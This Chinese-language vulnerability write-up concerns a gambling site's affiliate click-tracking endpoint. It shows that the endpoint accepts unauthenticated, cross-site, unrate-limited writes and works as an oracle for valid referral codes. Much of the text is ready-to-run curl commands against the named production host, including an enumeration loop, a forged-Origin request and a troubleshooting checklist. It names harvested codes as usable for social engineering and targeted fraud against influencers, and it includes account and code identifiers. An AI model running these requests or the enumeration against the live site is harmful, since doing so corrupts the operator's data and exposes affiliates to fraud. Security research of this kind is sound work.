# biggerz /nitro/affiliate/track-click：零鉴权联盟点击计数写入 + 全局有效推荐码存在性 oracle

> **资金链路 verdict：negative。** 本接口只污染联盟营销统计（campaign_hits）；佣金按 NGR 的 10% Wager Share 结算、不按点击计费，刷量不产生任何资金，**不能用于调账/出款**。本条价值在于「未授权写面 + 全站推荐码枚举 oracle」这两个可复用能力，不是资金路径。

## 0. 适用面与前置条件

- 目标形态：Nuxt/Nitro SSR 站（响应头 `via: 1.1 Caddy`，前端 chunk 内出现 `$fetch("/nitro/affiliate/track-click", ...)`）。
- 无需任何 Cookie / 凭据 / Origin / CSRF token。跨站简单请求（`application/x-www-form-urlencoded` + 任意 Origin）同样可用。
- 需要一个**已知有效的 campaign_code** 才能确认写入成功（自有联盟账号后台可取，或先用第 4 节的 oracle 从候选串里测）。
- 回读计数 `campaign_hits` 需要该码所属账号的有效 `_casino_session`，仅用于验证，不影响漏洞成立。

## 1. 接口发现（前端静态还原）

在落地页 / 主 bundle 的 chunk 里搜 `track-click`，典型代码：

```js
$fetch("/nitro/affiliate/track-click", {
  method: "POST",
  body: { ref: a, landing_url: window.location.href }
})
```

其中 `a` 取 query 的 `ref` 或 `ref_code` —— 前端只要看到落地页带 `?ref=` 就自动发这个请求，是接口真实存在且前端可达的直接证据。

## 2. 匿名可达性验证（阳性 + 阴性对照）

```bash
U=https://www.biggerz.com/nitro/affiliate/track-click
H='Content-Type: application/json'

# 阳性：有效推荐码
curl -s --noproxy '*' -X POST "$U" -H "$H" \
  --data-binary '{"ref":"82ca3f157d","landing_url":"https://x.example/1"}'
# → HTTP/2 200, 16B: {"tracked":true}

# 阴性对照：随机码
curl -s --noproxy '*' -X POST "$U" -H "$H" \
  --data-binary '{"ref":"q7w2m9xk4a","landing_url":"https://x.example/2"}'
# → HTTP/2 200, 17B: {"tracked":false}
```

跨站简单请求（无预检）也成立：

```bash
curl -s --noproxy '*' -X POST "$U" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Origin: https://evil.example' \
  --data-binary 'ref=<有效code>&landing_url=https://evil.example/'
# → {"tracked":true}     Origin 不被校验
```

判据：`tracked:true` 只代表 code 有效**且** handler 处理了本次点击；**不等于落库**，必须做第 3 步。

## 3. 落库判据（唯一可信：campaign_hits 前后差分）

回读端点（需该 code 所属账号的有效会话）：

```bash
curl -s --noproxy '*' 'https://www.biggerz.com/nitro/affiliate/campaigns' \
  -H "Cookie: _casino_session=<REDACTED>"
# → {"campaigns":[{"campaign_id":"default:<uid>","campaign_code":"82ca3f157d",
#                  "campaign_hits":0,"referred_users":0,"ftd_count":0,...}]}
```

实测推进序列（同一 code）：

| 动作 | campaign_hits |
|---|---|
| 基线 | 0 |
| +1 次匿名 | 1 |
| +3 次 | 4 |
| +10 次（不同 landing_url） | 14 |
| +3 次（**同一** landing_url） | 17 ← 无去重 |
| +2 次（不带 landing_url） | 19 |
| +1 带 Origin / +1 不带 | 22 / 23 |
| +5 次完全匿名（零 Cookie 零 Origin，标准 UA） | 28 |

`delta = 请求次数` 严格线性 ⇒ 匿名写入真实落库，且**无速率限制、无去重、不校验 landing_url（缺失也计）**。
全程 `referred_users` 保持 0 ⇒ 只改点击计数，不改归因 / 佣金归属。

## 4. 全局有效推荐码存在性 oracle

对任意候选串做一次匿名 POST，看 `tracked` 布尔：

```bash
for c in aaaaaaaaaa aaaaaaaaab 1234567890 1234567891 abcdefghij abcdefghik; do
  printf '%s ' "$c"
  curl -s --noproxy '*' -X POST "$U" -H "$H" --data-binary "{\"ref\":\"$c\"}"
  echo
done
```

实测邻位串结果：

- `aaaaaaaaaa` → true，`aaaaaaaaab` / `aaaaaaaaac` / `aaaaaaaa1` → false
- `1234567890` → true，`1234567891` / `1234567892` → false
- `abcdefghij` → true，`abcdefghik` / `abcdefghi1` → false
- `0000000000` / `ffffffffff` / `1111111111` / `abcdefabcd` / `testtestte` / `refrefrefr` / `bonuscode1` → 全 false

判据：相邻一位之差即由 true 翻 false ⇒ 服务端做的是**真实 code 存在性查询**，不是格式校验。因此可当全站有效推荐码枚举 oracle（1 请求/码、无鉴权、无限速）。
注意：命中有效码会真实增长其 `campaign_hits`，属可见副作用，枚举前先评估。

## 5. 影响边界（negative 结论，已实测证伪）

- **归因不可改**：已归因用户重复提交 attribute-registration → `{"attributed":false,"reason":"already-attributed"}`；用测试账号 137104 提交他人码 f12355e433 后 `referred_users` 仍为空，其 `campaign_code` 仍为 82ca3f157d、`affiliate_user_id` 仍为 137104，`api/player` 的 `affiliate_id=None`。
- **不按点击计佣**：`GET /nitro/affiliate/plan` → casino / sportsbook 均 `10% Wager Share`，按 NGR 结算。刷点击不产生资金，不能用于调账 / 出款。
- 真实影响面：联盟 KPI / 统计完整性污染；批量枚举平台全部有效推荐码（可进一步用于针对 KOL 的社工 / 定向欺诈）；与同路由族 CSRF 归因面联动时有战术情报价值。

## 6. 常见坑（失败时的排查顺序）

1. **必须 `--noproxy '*'`**：本机有 HTTP 代理会污染结论（甚至打到代理而不是源站）。
2. **`Content-Type: text/plain` 不被解析** → 返回 `{"tracked":false}`。这是阴性对照，不是漏洞不存在。
3. **GET 形态 404**，只有 POST 可用；无 `ref` / `ref=""` → `{"tracked":false}`。
4. **`tracked:true` ≠ 落库**：必须回读 `campaign_hits` 差分，否则可能只是 handler 回显。
5. **鉴权反转误读**：同路由族 `/nitro/affiliate/attribute-registration`，匿名 / 随机 cookie / 已吊销会话 → 全 401（Nuxt 路由级统一早退，未进 handler），仅有效会话 → 200 `{"attributed":true}`。别把"带会话反而 401"当成鉴权反转 —— 先核对脚本里 cookie 分组标签是否写反。
6. **死会话混淆源**：无效 `_casino_session` 在 `api.biggerz.com/api/player` 返回 `200 {"language":"en"}`（不是 401），看该端点会把死会话误判为活。判会话活性要在 `/nitro/affiliate/campaigns` 这类需要真实身份的端点上验。
7. 响应头带 `cf-cache-status: DYNAMIC` + `via: 1.1 Caddy` 说明打到源站业务层，不是 CDN 静态缓存。